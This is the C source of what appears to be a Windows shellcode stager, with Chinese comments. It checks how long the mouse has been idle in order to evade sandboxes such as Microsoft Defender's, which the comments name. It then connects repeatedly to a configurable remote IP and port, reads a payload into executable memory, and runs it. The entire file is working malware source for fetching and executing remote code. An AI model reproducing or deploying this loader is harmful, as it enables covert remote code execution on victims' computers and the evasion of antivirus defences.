#include "../shellcode.h"
#include "Common.h"

SC_EXPORT_DATA(WORD, Port)
SC_EXPORT_DATA(UCHAR, ip1)
SC_EXPORT_DATA(UCHAR, ip2)
SC_EXPORT_DATA(UCHAR, ip3)
SC_EXPORT_DATA(UCHAR, ip4)
//SC_EXPORT_DATA(BYTE, debugflag)

typedef  void (WINAPI *InitEnv)(PSCENV pEnv);
SC_EXPORT_DATA(InitEnv, import_InitEnv)
//SC_EXPORT_DATA(InitEnv, import_adda)

//typedef  bool (WINAPI* IsRunningInVM)(PSCENV pEnv);
//SC_EXPORT_DATA(IsRunningInVM, import_IsRunningInVM)
//函数入口点
SC_EXPORT void first_ShellCodeOEP()
{
	SCENV env;
	import_InitEnv(&env);
	//env.m_pfnMessageBoxA(0, 0, 0, 0);
	//沙箱 过微软自带的defender 沙箱
	//-----------------------------------------
	LASTINPUTINFO lii = { 0 };
	lii.cbSize = sizeof(LASTINPUTINFO);
	env.m_pGetLastInputInfo(&lii);
	DWORD currentTime = env.m_pGetTickCount();
	// 如果鼠标没有活动超过 10 分钟，可能是沙箱环境
	if ((currentTime - lii.dwTime) > 200 * 1000)
	{
		env.m_pfnMessageBoxA(0, 0, 0, 0);
		return;
	}
	//if (debugflag)
	//{
	//	if (!import_IsRunningInVM(&env))
	//	{
	//		env.m_pfnMessageBoxA(0, 0, 0, 0);
	//		return;
	//	}
	//}
	//import_adda(&env);
	WSADATA wsaData;
	SOCKET sock = INVALID_SOCKET;
	Mysockaddr_in serv_addr;
	int totalBytesReceived = 0, bytesReceived = 0;

	env.m_pfnWSAStartup(MAKEWORD(2, 2), &wsaData);
	sock = env.m_pfnSocket(AF_INET, SOCK_STREAM, 0);
	if (sock == INVALID_SOCKET) return;
	serv_addr.sin_family = AF_INET;

	serv_addr.sin_port = env.m_pfnHtons(Port);
	serv_addr.sin_addr.S_un.S_un_b.s_b1 = ip1;
	serv_addr.sin_addr.S_un.S_un_b.s_b2 = ip2;
	serv_addr.sin_addr.S_un.S_un_b.s_b3 = ip3;
	serv_addr.sin_addr.S_un.S_un_b.s_b4 = ip4;
	
	while (env.m_pfnConnect(sock, (struct sockaddr*)&serv_addr, sizeof(serv_addr)) == -1)
	{
		env.m_pfnWaitForSingleObject(env.m_pfnGetCurrentThread(), 1000 * 10);
	}

	char* execMem = (char*)env.m_pfnVirtualAlloc(nullptr, 700 * 1024, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	const int buffersize = 4096;				// 接收缓冲区
	// 接收数据到分配的可执行内存
	while (1)
	{
		bytesReceived = env.m_pfnRecv(sock, execMem + totalBytesReceived, buffersize, 0);

		if (bytesReceived > 0)
		{
			totalBytesReceived += bytesReceived;
		}
		else if (bytesReceived == 0)
		{
			// 数据接收完成（连接关闭）
			break;
		}
		else if (bytesReceived < 0)
		{
			// 超时，认为接收完成
			break;
		}
		else
		{
			//// 其他接收错误
			//env.m_pfnClosesocket(sock);
			//env.m_pfnWSACleanup();
			return;
		}
	}
	((void(*)(WORD))execMem)(Port);
}
